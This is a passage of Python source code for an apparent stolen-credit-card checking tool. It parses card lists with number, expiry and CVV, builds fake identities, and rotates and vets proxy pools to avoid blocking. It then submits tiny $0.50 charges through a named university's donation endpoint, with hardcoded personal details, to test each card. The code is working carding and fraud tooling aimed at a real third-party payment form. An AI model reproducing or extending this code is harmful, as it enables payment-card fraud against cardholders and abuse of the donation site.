        "762 Birchwood Ct", "519 Pinecrest Way", "934 Meadowbrook Rd", "675 Riverview Pl",
    ]
    locations = [
        ("Atlanta", "GA", "30303"),
        ("Charlotte", "NC", "28202"),
        ("Austin", "TX", "78701"),
        ("Orlando", "FL", "32801"),
        ("Columbus", "OH", "43215"),
        ("Denver", "CO", "80202"),
    ]
    domains = ["gmail.com", "outlook.com", "yahoo.com", "icloud.com"]

    first = random.choice(first_names)
    last = random.choice(last_names)
    city, state, zip_code = random.choice(locations)
    street = random.choice(streets)
    suffix = "".join(random.choices("0123456789", k=4))
    email = f"{first.lower()}.{last.lower()}{suffix}@{random.choice(domains)}"
    phone = "".join(random.choices("23456789", k=1)) + "".join(random.choices("0123456789", k=9))

    return {
        "first_name": first,
        "last_name": last,
        "full_name": f"{first} {last}",
        "email": email,
        "phone": phone,
        "address": street,
        "city": city,
        "state": state,
        "zip": zip_code,
    }

def parse_card(entry: str) -> Optional[Tuple[str, str, str, str]]:
    cleaned = entry.strip()
    if not cleaned or cleaned.startswith("#"):
        return None
    
    # Extract all digits sequences from the line
    digits = re.findall(r"\d+", cleaned)
    
    # A valid card line needs at least: Card Number, Month, Year, CVV (4 groups of digits)
    if len(digits) < 4:
        return None
        
    card_num = digits[0]
    # Handle month/year formatting safely based on length
    if len(digits[1]) == 4 and len(digits[2]) <= 2: # Sometimes year comes before month
        card_yy, card_mm = digits[1], digits[2]
    else:
        card_mm, card_yy = digits[1], digits[2]
        
    card_cvv = digits[3]
    
    # Basic validation lengths
    if not (13 <= len(card_num) <= 19) or not (1 <= int(card_mm) <= 12) or len(card_cvv) < 3:
        return None
        
    return card_num, card_mm.zfill(2), card_yy[-2:], card_cvv



# ============================================================================
# FRESH PROXY MANAGER (COOLDOWN & POOL ROTATION)
# ============================================================================

class FreshProxyManager:
    def __init__(self, proxy_file: Path, cooldown_seconds: int = PROXY_ERROR_COOLDOWN_SEC):
        self.proxy_file = proxy_file
        self.cooldown_seconds = cooldown_seconds
        self._lock = threading.Lock()
        self._proxies: List[str] = []
        self._cooldowns: Dict[str, float] = {}
        self._cursor = 0
        self.reload()

    def _load_from_disk_unlocked(self) -> None:
        """Load persisted proxies from disk without acquiring the manager lock."""
        disk_path = getattr(self, "storage_path", None) or getattr(self, "file_path", None) or getattr(self, "proxy_file", None)
        if not disk_path:
            return
        try:
            p = Path(disk_path)
            if not p.exists():
                return
            raw = p.read_text(encoding="utf-8").strip()
            if not raw:
                return
            loaded_proxies = []
            try:
                data = json.loads(raw)
                if isinstance(data, dict):
                    items = data.get("proxies") or data.get("items") or []
                elif isinstance(data, list):
                    items = data
                else:
                    items = []
                for item in items:
                    if isinstance(item, str) and item.strip():
                        loaded_proxies.append(item.strip())
                    elif isinstance(item, dict):
                        proxy_val = item.get("proxy") or item.get("url") or item.get("address")
                        if proxy_val:
                            loaded_proxies.append(str(proxy_val).strip())
            except Exception:
                for line in raw.splitlines():
                    cleaned = line.strip()
                    if cleaned and not cleaned.startswith("#"):
                        loaded_proxies.append(cleaned)

            if hasattr(self, "proxies") and isinstance(self.proxies, list):
                self.proxies = list(dict.fromkeys(loaded_proxies))
            elif hasattr(self, "_proxies") and isinstance(self._proxies, list):
                self._proxies = list(dict.fromkeys(loaded_proxies))
        except Exception as exc:
            logger.warning("[FreshProxyManager] _load_from_disk_unlocked failed: %s", exc)


    @staticmethod
    def _infer_default_scheme(port: int) -> str:
        # Common SOCKS ports default to socks5; standard HTTP/HTTPS proxy ports default to http
        if port in {1080, 1081, 1085, 9050, 9150, 10800}:
            return "socks5"
        return "http"

    @staticmethod
    def detect_proxy_scheme(raw: str) -> Optional[str]:
        """Detects the proxy protocol (http, https, socks4, socks5) without filtering."""
        if not raw:
            return None
        s = raw.strip().strip('"').strip("'").rstrip(",")
        if not s or s.startswith("#") or s.endswith(".pointto"):
            return None

        SOCKS5_PORTS = {1080, 1081, 1085, 9050, 9150, 10800}
        SOCKS4_PORTS = {4145, 4153}

        if "://" in s:
            scheme, _ = s.split("://", 1)
            scheme = scheme.lower().strip()
            if scheme == "socks5h":
                scheme = "socks5"
            return scheme if scheme in {"http", "https", "socks4", "socks5"} else None

        port_str = ""
        if "@" in s:
            _, hostport = s.rsplit("@", 1)
            if ":" in hostport:
                port_str = hostport.rsplit(":", 1)[-1].strip()
        else:
            parts = s.split(":")
            if len(parts) == 4 and parts[1].strip().isdigit() and not parts[2].strip().isdigit():
                port_str = parts[1].strip()
            elif ":" in s:
                port_str = s.rsplit(":", 1)[-1].strip()

        if port_str.isdigit():
            p_num = int(port_str)
            if p_num in SOCKS5_PORTS:
                return "socks5"
            if p_num in SOCKS4_PORTS:
                return "socks4"
        return "http"

    @staticmethod
    def parse_proxy(raw: str) -> Optional[str]:
        """Detects proxy type, but only returns/allows HTTP proxies into the pool."""
        if not raw:
            return None
        s = raw.strip().strip('"').strip("'").rstrip(",")
        if not s or s.startswith("#") or s.endswith(".pointto"):
            return None

        detected_scheme = FreshProxyManager.detect_proxy_scheme(s)
        if detected_scheme != "http":
            return None

        if "://" in s:
            _, rest = s.split("://", 1)
        else:
            rest = s

        scheme = "http"

        rest = rest.strip()
        if not rest:
            return None

        def _clean_host_port(hp: str) -> Optional[Tuple[str, str]]:
            hp = hp.strip()
            if hp.startswith("["):
                if "]:" not in hp:
                    return None
                host_part, port_part = hp.rsplit("]:", 1)
                host_clean = (host_part + "]").strip()
                port_clean = port_part.strip()
            else:
                if ":" not in hp:
                    return None
                host_clean, port_clean = hp.rsplit(":", 1)
                host_clean = host_clean.strip()
                port_clean = port_clean.strip()
            if not host_clean or not port_clean.isdigit():
                return None
            port_num = int(port_clean)
            if not (1 <= port_num <= 65535):
                return None
            return host_clean, str(port_num)

        if "@" in rest:
            auth, hostport = rest.rsplit("@", 1)
            if ":" not in auth:
                return None
            user, pwd = auth.split(":", 1)
            hp_parsed = _clean_host_port(hostport)
            if not hp_parsed:
                return None
            host, port = hp_parsed
            return f"{scheme}://{user.strip()}:{pwd.strip()}@{host}:{port}"

        parts = rest.split(":")
        if len(parts) == 4 and parts[1].strip().isdigit() and not parts[2].strip().isdigit():
            host, port, user, pwd = [p.strip() for p in parts]
            if port.isdigit() and 1 <= int(port) <= 65535 and host:
                return f"{scheme}://{user}:{pwd}@{host}:{int(port)}"

        hp_parsed = _clean_host_port(rest)
        if not hp_parsed:
            return None
        host, port = hp_parsed
        return f"{scheme}://{host}:{port}"

    @staticmethod
    def to_requests_dict(normalized_proxy: Optional[str]) -> Optional[Dict[str, str]]:
        if not normalized_proxy:
            return None
        parsed = FreshProxyManager.parse_proxy(normalized_proxy)
        if not parsed or not parsed.startswith("http://"):
            return None
        return {"http": parsed, "https": parsed}

    def reload(self) -> List[str]:
        loaded: List[str] = []
        seen = set()
        for path in (self.proxy_file, PROXIES_LIVE_FILE, CC_PROXIES_FILE):
            if not path.exists():
                continue
            for line in path.read_text(encoding="utf-8", errors="ignore").splitlines():
                parsed = self.parse_proxy(line)
                if parsed and parsed.startswith("http://") and parsed not in seen:
                    seen.add(parsed)
                    loaded.append(parsed)
        with self._lock:
            self._proxies = loaded
            self._cooldowns.clear()
            self._cursor = 0
        logger.info("[ProxyManager] Loaded %d unique HTTP proxies.", len(loaded))
        return list(loaded)

    def add_proxies(self, raw_entries: List[str], verify_live: bool = True) -> int:
        candidates: List[str] = []
        seen_cand = set()
        with self._lock:
            existing = set(self._proxies)

        for item in raw_entries:
            parsed = self.parse_proxy(item)
            if parsed and parsed.startswith("http://") and parsed not in existing and parsed not in seen_cand:
                seen_cand.add(parsed)
                candidates.append(parsed)

        if verify_live and candidates:
            verified: List[str] = []
            with ThreadPoolExecutor(max_workers=min(24, len(candidates))) as pool:
                futs = {pool.submit(is_proxy_live, p): p for p in candidates}
                for fut in as_completed(futs):
                    p = futs[fut]
                    try:
                        if fut.result() and p.startswith("http://"):
                            verified.append(p)
                    except Exception:
                        pass
            candidates = verified

        added = 0
        with self._lock:
            existing = set(self._proxies)
            for parsed in candidates:
                if parsed.startswith("http://") and parsed not in existing:
                    existing.add(parsed)
                    self._proxies.append(parsed)
                    added += 1
            if added:
                r2_write_text("data/proxies.txt", "\n".join(self._proxies) + "\n", dest_local=self.proxy_file)
        logger.info("[ProxyManager] Added %d new live HTTP proxies (total=%d).", added, len(self._proxies))
        return added

    def record_failure(self, proxy: Optional[str], reason: str = "") -> None:
        if not proxy or not proxy.startswith("http://"):
            return
        low = (reason or "").lower()
        # Longer cooldown for proxies that reset TLS/connections or return CGI/env dumps
        heavy_penalty = any(
            k in low
            for k in (
                "connection reset",
                "connection aborted",
                "remotedisconnected",
                "cgi/env",
                "html/trap",
                "non-json",
                "proxyerror",
            )
        )
        cooldown_mult = 2.5 if heavy_penalty else 1.0
        with self._lock:
            self._cooldowns[proxy] = time.time() + (self.cooldown_seconds * cooldown_mult)
            if not hasattr(self, "_good_proxies"):
                self._good_proxies: List[str] = []
            if heavy_penalty and proxy in self._good_proxies:
                self._good_proxies.remove(proxy)

    def record_success(self, proxy: Optional[str]) -> None:
        if not proxy or not proxy.startswith("http://"):
            return
        with self._lock:
            self._cooldowns.pop(proxy, None)
            if not hasattr(self, "_good_proxies"):
                self._good_proxies = []
            if proxy in self._good_proxies:
                self._good_proxies.remove(proxy)
            self._good_proxies.insert(0, proxy)
            self._good_proxies = self._good_proxies[:20]

    def get_next_proxy(self, exclude: Optional[set] = None) -> Optional[str]:
        excluded = exclude or set()
        with self._lock:
            if not self._proxies:
                self._load_from_disk_unlocked()
            if not self._proxies:
                return None

            now = time.time()
            expired = [p for p, exp in self._cooldowns.items() if exp <= now]
            for p in expired:
                self._cooldowns.pop(p, None)

            if not hasattr(self, "_good_proxies"):
                self._good_proxies = []
            if not hasattr(self, "_good_cursor"):
                self._good_cursor = 0

            # 1. Rotate through non-cooled-down HTTP proxies in the main pool first
            total = len(self._proxies)
            for _ in range(total):
                idx = self._cursor % total
                self._cursor = (self._cursor + 1) % total
                candidate = self._proxies[idx]
                if not candidate.startswith("http://"):
                    continue
                if candidate not in self._cooldowns and candidate not in excluded:
                    return candidate

            # 2. Otherwise rotate through known-good HTTP proxies
            eligible_good = [
                good for good in self._good_proxies
                if (
                    good.startswith("http://")
                    and good in self._proxies
                    and good not in self._cooldowns
                    and good not in excluded
                )
            ]
            if eligible_good:
                g_idx = self._good_cursor % len(eligible_good)
                self._good_cursor = (self._good_cursor + 1) % len(eligible_good)
                return eligible_good[g_idx]

            # 3. Fallback if all are on cooldown: pick shortest remaining cooldown
            http_proxies = [
                p for p in self._proxies
                if p.startswith("http://") and p not in excluded
            ]
            if not http_proxies:
                return None
            return min(http_proxies, key=lambda p: self._cooldowns.get(p, 0.0))


    def active_probe_pool(self, max_test: int = 25, workers: int = 24, keep_top: int = 15) -> List[str]:
        """Reloads proxy files, keeps only HTTP proxies, runs a fast TCP + live probe, and promotes only clean live HTTP proxies."""
        self.reload()
        with self._lock:
            raw_snapshot = list(self._proxies)
            pool_snapshot = [p for p in raw_snapshot if isinstance(p, str) and p.startswith("http://")]
            if len(pool_snapshot) != len(raw_snapshot):
                self._proxies = list(pool_snapshot)

        if not pool_snapshot:
            logger.warning("[ProxyPoolCheck] HTTP proxy pool is empty.")
            return []

        # 1. Instant TCP socket pre-filter to drop completely dead IPs in <2s
        def _tcp_ok(p_url: str) -> bool:
            if not p_url.startswith("http://"):
                return False
            try:
                host = _extract_proxy_host(p_url)
                port = int(p_url.rsplit(":", 1)[-1])
                return _tcp_check_host_port(host, port, timeout=2.0)
            except Exception:
                return False

        sample = [p for p in pool_snapshot[:max_test] if p.startswith("http://")]
        tcp_alive: List[str] = []
        dead_found: List[str] = []

        with ThreadPoolExecutor(max_workers=min(workers, len(sample))) as tcp_pool:
            tcp_futs = {tcp_pool.submit(_tcp_ok, p): p for p in sample}
            for fut in as_completed(tcp_futs):
                p = tcp_futs[fut]
                if fut.result():
                    tcp_alive.append(p)
                else:
                    dead_found.append(p)

        # 2. HTTP/Target live check only on TCP-reachable HTTP proxies
        live_found: List[str] = []
        if tcp_alive:
            with ThreadPoolExecutor(max_workers=min(workers, len(tcp_alive))) as pool:
                future_map = {pool.submit(is_proxy_live, p): p for p in tcp_alive if p.startswith("http://")}
                for fut in as_completed(future_map):
                    proxy_item = future_map[fut]
                    try:
                        ok = bool(fut.result())
                    except Exception:
                        ok = False
                    if ok and proxy_item.startswith("http://"):
                        live_found.append(proxy_item)
                    else:
                        dead_found.append(proxy_item)

        now = time.time()
        with self._lock:
            for bad_p in dead_found:
                self._cooldowns[bad_p] = now + (self.cooldown_seconds * 3)
            if live_found:
                clean_live = [p for p in live_found[:keep_top] if p.startswith("http://")]
                for good_p in clean_live:
                    self._cooldowns.pop(good_p, None)
                remaining = [
                    p for p in self._proxies
                    if p.startswith("http://") and p not in clean_live and p not in dead_found
                ]
                self._proxies = clean_live + remaining
                self._cursor = 0
            else:
                self._proxies = [
                    p for p in self._proxies
                    if p.startswith("http://") and p not in dead_found
                ]

        logger.info(
            "[ProxyPoolCheck] Active HTTP check finished: %d live, %d dead/cooldown (HTTP pool total=%d).",
            len(live_found),
            len(dead_found),
            len(pool_snapshot),
        )
        return [p for p in live_found[:keep_top] if p.startswith("http://")]


def ensure_healthy_proxy_pool(require_proxy: bool = False) -> Tuple[bool, Optional[str]]:
    """
    Actively checks the proxy pool before starting a check.
    Returns (has_live_proxy, first_live_proxy).
    If require_proxy=True, blocks DIRECT fallback when no live proxy responds.
    """
    live_list = PROXY_MANAGER.active_probe_pool()
    if live_list:
        return True, live_list[0]
    if require_proxy:
        return False, None
    logger.warning("[ProxyPoolCheck] No live proxy passed active check; falling back to DIRECT.")
    return True, None


PROXY_MANAGER = FreshProxyManager(PROXIES_FILE)


def load_proxies() -> List[str]:
    with PROXY_MANAGER._lock:
        return list(PROXY_MANAGER._proxies)


def replace_proxies_file(proxies: List[str]) -> None:
    merged: List[str] = []
    seen = set()

    if PROXIES_FILE.exists():
        for existing_line in PROXIES_FILE.read_text(encoding="utf-8", errors="ignore").splitlines():
            parsed_existing = PROXY_MANAGER.parse_proxy(existing_line)
            if parsed_existing and parsed_existing.startswith("http://") and parsed_existing not in seen:
                seen.add(parsed_existing)
                merged.append(parsed_existing)

    for p in proxies:
        parsed = PROXY_MANAGER.parse_proxy(p)
        if parsed and parsed.startswith("http://") and parsed not in seen:
            seen.add(parsed)
            merged.append(parsed)

    with PROXY_MANAGER._lock:
        PROXY_MANAGER._proxies = merged
        PROXY_MANAGER._cooldowns.clear()
        PROXY_MANAGER._cursor = 0
        r2_write_text("data/proxies.txt", "\n".join(merged) + ("\n" if merged else ""), dest_local=PROXIES_FILE)


_PROXY_PROBE_URLS = [
    "http://ip-api.com/json/?fields=status,countryCode,query",
    "https://api.ipify.org?format=json",
    "http://icanhazip.com",
]


def _probe_target_via_proxy(proxy_map: Dict[str, str], timeout_tuple: Tuple[float, float] = (CONNECT_TIMEOUT, READ_TIMEOUT)) -> Tuple[bool, str]:
    target_url = load_api_config().get("CHECKOUT_URL", DEFAULT_CONFIG["CHECKOUT_URL"])
    ua = load_api_config().get("USER_AGENT", DEFAULT_CONFIG["USER_AGENT"])
    try:
        resp = requests.get(
            target_url,
            proxies=proxy_map,
            headers={
                "User-Agent": ua,
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            },
            timeout=timeout_tuple,
            verify=False,
        )
        if resp.status_code in (403, 407, 501, 502, 503, 504):
            return False, f"HTTP {resp.status_code}"
        if 200 <= resp.status_code < 500:
            return True, f"HTTP {resp.status_code}"
        return False, f"HTTP {resp.status_code}"
    except requests.Timeout:
        return False, "Timeout"
    except Exception as exc:
        return False, str(exc)[:80]


_PROBE_SESSION = requests.Session()
_PROBE_SESSION.trust_env = False
_PROBE_SESSION.mount("http://", HTTPAdapter(pool_connections=32, pool_maxsize=64, max_retries=0))
_PROBE_SESSION.mount("https://", HTTPAdapter(pool_connections=32, pool_maxsize=64, max_retries=0))


def _probe_proxy_once(proxy_map: Dict[str, str]) -> Tuple[bool, str]:
    """Quickly checks outbound connectivity & exit IP via lightweight endpoints."""
    ua = load_api_config().get("USER_AGENT", DEFAULT_CONFIG["USER_AGENT"])
    for probe_url in _PROXY_PROBE_URLS:
        try:
            resp = _PROBE_SESSION.get(
                probe_url,
                proxies=proxy_map,
                headers={"User-Agent": ua},
                timeout=(PROXY_PROBE_CONNECT_TIMEOUT, PROXY_PROBE_READ_TIMEOUT),
                verify=False,
            )
            if resp.status_code == 407:
                return False, ""
            if 200 <= resp.status_code < 500:
                ip_found = ""
                try:
                    data = resp.json()
                    if isinstance(data, dict):
                        ip_found = str(data.get("query") or data.get("ip") or "").strip()
                except Exception:
                    txt = (resp.text or "").strip()
                    if txt and len(txt) <= 45:
                        ip_found = txt.splitlines()[0].strip()
                return True, ip_found
        except Exception:
            continue
    return False, ""


def is_proxy_live(proxy: str) -> bool:
    parsed = PROXY_MANAGER.parse_proxy(proxy)
    if not parsed:
        return False
    proxy_map = PROXY_MANAGER.to_requests_dict(parsed)
    ok_target, _ = _probe_target_via_proxy(
        proxy_map,
        timeout_tuple=(PROXY_PROBE_CONNECT_TIMEOUT, PROXY_PROBE_READ_TIMEOUT),
    )
    if ok_target:
        return True
    ok_ip, _ = _probe_proxy_once(proxy_map)
    return ok_ip


def _fast_ip_intel(ip_str: str) -> Tuple[str, str, str]:
    """Single lightweight lookup returning (proxy_type, country_code, location)."""
    if not ip_str or _is_non_public_proxy_ip(ip_str):
        return "Unknown", "", "Unknown"
    try:
        resp = _PROBE_SESSION.get(
            f"http://ip-api.com/json/{ip_str}?fields=status,country,countryCode,city,isp,org,as,mobile,hosting",
            timeout=(2.5, 3.0),
            verify=False,
        )
        if resp.status_code == 200:
            data = resp.json()
            if data.get("status") == "success":
                cc = str(data.get("countryCode") or "").strip().upper()
                country = str(data.get("country") or "Unknown")
                city = str(data.get("city") or "").strip()
                loc = f"{city}, {country}" if city and city.lower() != country.lower() else country
                combined = f"{data.get('isp', '')} {data.get('org', '')} {data.get('as', '')}".lower()
                is_dc = bool(data.get("hosting")) or any(
                    re.search(rf"\b{re.escape(k)}\b", combined) for k in (_QUALITY_DC_KEYWORDS | _QUALITY_DC_ASNS)
                )
                if is_dc:
                    p_type = "Datacenter"
                elif data.get("mobile"):
                    p_type = "Mobile"
                else:
                    p_type = "Residential/ISP"
                return p_type, cc, loc
    except Exception:
        pass
    return "Unknown", "", "Unknown"


PROXY_TCP_TIMEOUT_SEC = 3.5


def _tcp_check_host_port(host: str, port: int, timeout: float = PROXY_TCP_TIMEOUT_SEC) -> bool:
    try:
        with socket.create_connection((host, int(port)), timeout=timeout):
            return True
    except Exception:
        return False

PROXY_PROBE_CLOCK_LOG = True
PROXY_PROBE_LOG_ERRORS = True


def _check_proxy_fast(proxy: str) -> Tuple[bool, str, str, int, str, str]:
    """
    Fast TCP + outbound IP + light target check with configurable timeouts.
    Returns (is_live, exit_ip, location_label, ping_ms, proxy_type, flag).
    """
    parsed = PROXY_MANAGER.parse_proxy(proxy)
    if not parsed:
        return False, "", "Invalid", 0, "Unknown", "🌐"

    host = _extract_proxy_host(parsed)
    port_part = parsed.rsplit(":", 1)[-1]
    if not port_part.isdigit() or not _tcp_check_host_port(host, int(port_part), timeout=PROXY_TCP_TIMEOUT_SEC):
        return False, "", "Dead", 0, "Unknown", "🌐"

    proxy_map = PROXY_MANAGER.to_requests_dict(parsed)
    ua = load_api_config().get("USER_AGENT", DEFAULT_CONFIG["USER_AGENT"])
    conn_t = float(PROXY_PROBE_CONNECT_TIMEOUT)
    read_t = float(PROXY_PROBE_READ_TIMEOUT)

    start_clock = time.perf_counter()
    start_wall = time.time()
    exit_ip = ""
    outbound_ok = False
    probed_url = ""
    last_err = "no_probe_url"

    for probe_url in _PROXY_PROBE_URLS:
        try:
            resp = _PROBE_SESSION.get(
                probe_url,
                proxies=proxy_map,
                headers={"User-Agent": ua},
                timeout=(conn_t, read_t),
                verify=False,
            )
            if resp.status_code == 407:
                last_err = "HTTP_407_AUTH"
                break
            if 200 <= resp.status_code < 400:
                outbound_ok = True
                probed_url = probe_url
                last_err = f"HTTP_{resp.status_code}"
                try:
                    data = resp.json()
                    if isinstance(data, dict):
                        exit_ip = str(data.get("query") or data.get("ip") or "").strip()
                except Exception:
                    txt = (resp.text or "").strip()
                    if txt and len(txt) <= 45:
                        exit_ip = txt.splitlines()[0].strip()
                break
            last_err = f"HTTP_{resp.status_code}"
        except Exception as exc:
            last_err = f"{type(exc).__name__}:{str(exc)[:60]}"
            continue

    end_clock = time.perf_counter()
    end_wall = time.time()
    ping_ms = max(1, int((end_clock - start_clock) * 1000))
    if PROXY_PROBE_CLOCK_LOG:
        err_part = f" err={last_err}" if (PROXY_PROBE_LOG_ERRORS and not outbound_ok) else ""
        logger.info(
            "[ProxyClock] proxy=%s ok=%s url=%s start=%.3f end=%.3f elapsed_ms=%d%s",
            _mask_proxy_for_display(parsed),
            outbound_ok,
            probed_url or "none",
            start_wall,
            end_wall,
            ping_ms,
            err_part,
        )

    if not outbound_ok:
        return False, "", "Dead", ping_ms, "Unknown", "🌐"

    # Quick check against target checkout page so dead/blocked-on-target proxies don't sneak through
    target_url = load_api_config().get("CHECKOUT_URL", DEFAULT_CONFIG["CHECKOUT_URL"])
    t0 = time.perf_counter()
    try:
        t_resp = _PROBE_SESSION.get(
            target_url,
            proxies=proxy_map,
            headers={"User-Agent": ua, "Accept": "text/html,*/*;q=0.8"},
            timeout=(conn_t, read_t),
            verify=False,
        )
        ping_ms = max(1, int((time.perf_counter() - t0) * 1000))
        if t_resp.status_code == 407:
            return False, exit_ip, "Proxy Auth Required", ping_ms, "Unknown", "🌐"
        if t_resp.status_code in (403, 501, 502, 503, 504):
            return False, exit_ip, f"Blocked HTTP {t_resp.status_code}", ping_ms, "Unknown", "🌐"
    except Exception:
        return False, exit_ip, "Target Unreachable", ping_ms, "Unknown", "🌐"

    ip_for_lookup = exit_ip if (exit_ip and not _is_non_public_proxy_ip(exit_ip)) else host
    rank_score, p_type, country = _score_proxy_intel(ip_for_lookup)
    if rank_score < 0:
        return False, "", "NonPublic", ping_ms, "NonPublic", "🌐"

    _, cc, loc = _fast_ip_intel(ip_for_lookup)
    if loc == "Unknown" and country != "Unknown":
        loc = country

    flag = _country_code_to_flag(cc) if cc else get_proxy_flag_display(parsed)
    if cc:
        with _PROXY_FLAG_LOCK:
            _PROXY_FLAG_CACHE[parsed] = flag
            _PROXY_FLAG_CACHE[proxy] = flag
    if loc != "Unknown":
        with _PROXY_GEO_LOCK:
            _PROXY_GEO_CACHE[ip_for_lookup] = loc

    return True, exit_ip or ip_for_lookup, loc, ping_ms, p_type, flag



def is_proxy_or_network_failure(text: str) -> bool:
    if not text:
        return True
    low = text.lower()
    signals = [
        "connection error",
        "proxy error",
        "could not connect",
        "<h1>could not connect</h1>",
        "this connection is not secure!",
        "socks4://",
        "socks5://",
        "socks5h://",
        "socks",
        "ssl",
        "tls",
        "handshake",
        "timed out",
        "timeout",
        "max retries exceeded",
        "connection reset",
        "connection aborted",
        "connection refused",
        "remote end closed",
        "forbidden",
        "403",
        "501",
        "502 bad gateway",
        "503 service unavailable",
        "504 gateway timeout",
    ]
    return any(sig in low for sig in signals)


def auto_request(
    url: str,
    method: str = "GET",
    headers: Optional[Dict[str, str]] = None,
    data: Optional[Dict[str, Any]] = None,
    params: Optional[Dict[str, Any]] = None,
    json_data: Optional[Dict[str, Any]] = None,
    session: Optional[requests.Session] = None,
    proxies: Optional[Dict[str, str]] = None,
    timeout: Optional[Tuple[float, float]] = None,
) -> requests.Response:
    req_session = session if session is not None else requests.Session()
    req_session.trust_env = False
    clean_headers = {k: v for k, v in (headers or {}).items() if v is not None}
    active_timeout = timeout or (CONNECT_TIMEOUT, READ_TIMEOUT)

    request_kwargs: Dict[str, Any] = {
        "url": url,
        "headers": clean_headers,
        "data": data,
        "params": params,
        "json": json_data,
        "proxies": proxies,
        "timeout": active_timeout,
        "verify": False,
    }
    request_kwargs = {k: v for k, v in request_kwargs.items() if v is not None}

    active_proxy_label = (proxies or {}).get("https") or (proxies or {}).get("http") or "DIRECT"
    logger.info(
        "[HTTP] %s %s via %s (connect=%ss, read=%ss)",
        method,
        url,
        active_proxy_label,
        active_timeout[0],
        active_timeout[1],
    )
    resp = req_session.request(method, **request_kwargs)
    logger.info("[HTTP] %s %s -> status=%s via %s", method, url, resp.status_code, active_proxy_label)
    return resp


def _run_single_attempt_with_proxy(
    card_num: str,
    card_cvv: str,
    card_yy: str,
    card_mm: str,
    proxy_str: Optional[str],
) -> Tuple[bool, str, str]:
    """Returns (is_network_or_proxy_error, formatted_result_str, raw_text)."""
    config = load_api_config()
    session = requests.Session()
    session.trust_env = False
    proxy_map = PROXY_MANAGER.to_requests_dict(proxy_str)

    page_url = config.get("CHECKOUT_URL", DEFAULT_CONFIG["CHECKOUT_URL"]).rstrip("/")
    aura_url = config.get("AURA_URL", DEFAULT_CONFIG["AURA_URL"]).rstrip("/")
    user_agent = config.get(
        "USER_AGENT",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
    )

    card_mm_fmt = str(card_mm).zfill(2)
    yy_digits = re.sub(r"\D", "", str(card_yy))
    card_yy_4 = f"20{yy_digits}" if len(yy_digits) == 2 else yy_digits

    try:
        headers_get = {
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
            "accept-language": "en-US,en;q=0.9",
            "cache-control": "no-cache",
            "pragma": "no-cache",
            "referer": page_url,
            "upgrade-insecure-requests": "1",
            "user-agent": user_agent,
        }
        get_resp = auto_request(page_url, method="GET", headers=headers_get, session=session, proxies=proxy_map)
        if get_resp.status_code in (403, 407, 501, 502, 503, 504):
            err_msg = f"Connection Error: GET status {get_resp.status_code}"
            return True, f"Declined | {err_msg}", get_resp.text or ""

        params = {"r": "8", "aura.ApexAction.execute": "1"}
        headers_post = {
            "accept": "*/*",
            "accept-language": "en-US,en;q=0.9",
            "cache-control": "no-cache",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://giving.morehouse.edu",
            "pragma": "no-cache",
            "referer": page_url,
            "user-agent": user_agent,
            "x-sfdc-lds-endpoints": "ApexActionController.execute:PORTAL_DonationController.submitDonation",
            "x-sfdc-page-scope-id": "b81fc2ac-c740-4f99-829c-0621e1363b4d",
            "x-sfdc-request-id": "162564000000337c15",
        }
        message_payload = {
            "actions": [
                {
                    "id": "90;a",
                    "descriptor": "aura://ApexActionController/ACTION$execute",
                    "callingDescriptor": "UNKNOWN",
                    "params": {
                        "namespace": "",
                        "classname": "PORTAL_DonationController",
                        "method": "submitDonation",
                        "params": {
                            "params": {
                                "firstName": "Harry",
                                "middleName": "",
                                "lastName": "hazard",
                                "prefix": "",
                                "suffix": "",
                                "degreeYear": "2007",
                                "orgName": "",
                                "email": "hazardbr6@gmail.com",
                                "emailType": "",
                                "phone": "8136163501",
                                "phoneType": "",
                                "country": "",
                                "address": "8706 E Broadway Ave",
                                "address2": "",
                                "addressType": "",
                                "city": "Tampa",
                                "state": "FL",
                                "zip": "33619",
                                "userType": "INDIVIDUAL",
                                "recurring": "ONE-TIME",
                                "frequency": None,
                                "numInstallments": None,
                                "recurringStartDate": None,
                                "hasTribute": False,
                                "isPledge": False,
                                "isAnonymous": True,
                                "tributeName": "",
                                "tributeType": "",
                                "comments": "",
                                "totalAmount": "0.5",
                                "designations": [
                                    {
                                        "Amount": 0.5,
                                        "DesignationRec": {
                                            "Id": "a2V3j0000065pxsEAA",
                                            "ucinn_ascendv2__External_System_ID__c": "100-990-5302-99",
                                            "ucinn_ascendv2__Acknowledgement_Description__c": "Fund for Morehouse (Area of Greatest Need)",
                                        },
                                    }
                                ],
                                "defaultAppeal": "FY21-UOD-PrimaryForm",
                                "paymentMethodType": "Credit Card",
                                "amount": 0.5,
                                "chargeAmount": 0.5,
                                "paymentWrapperRec": {
                                    "serviceChargeAmount": 0.5,
                                    "serviceCreditCardNumber": f" {card_num}",
                                    "serviceCreditCardExpMonth": card_mm_fmt,
                                    "serviceCreditCardExpYear": card_yy_4,
                                    "serviceCreditCardAuthCode": card_cvv,
                                    "serviceName": "jamal eler",
                                    "serviceEmailAddress": "hazardbr6@gmail.com",
                                    "serviceBillingAddressLine1": "8706 E Broadway Ave",
                                    "serviceBillingAddressLine2": "",
                                    "serviceBillingAddressCity": "Tampa",
                                    "serviceBillingAddressState": "FL",
                                    "serviceBillingAddressZip": "33619",
                                    "serviceBillingAddressCountry": "",
                                },
                            }
                        },
                        "cacheable": False,
                        "isContinuation": False,
                    },
                }
            ]
        }
        aura_context = {
            "mode": "PROD",
            "fwuid": "ZjkyMTR4bndvTWpXNFdfN1kxVEkxd2tVMjdnTGFERUU2S3FfSVdrcU92bkExNS4zLjE2MDEx",
            "app": "siteforce:communityApp",
            "loaded": {"APPLICATION@markup://siteforce:communityApp": "1919_p_UNHwnUfNHtXRD9ejXneg"},
            "dn": [],
            "globals": {},
            "uad": True,
        }
        form_data = {
            "message": json.dumps(message_payload, separators=(",", ":")),
            "aura.context": json.dumps(aura_context, separators=(",", ":")),
            "aura.pageURI": "/s/give-now",
            "aura.token": "null",
        }

        response_post = auto_request(
            aura_url,
            method="POST",
            headers=headers_post,
            params=params,
            data=form_data,
            session=session,
            proxies=proxy_map,
        )
        raw_text = (response_post.text or "").strip()

        if response_post.status_code in (403, 407, 501, 502, 503, 504):
            return True, f"Declined | Connection Error: HTTP {response_post.status_code}", raw_text
            

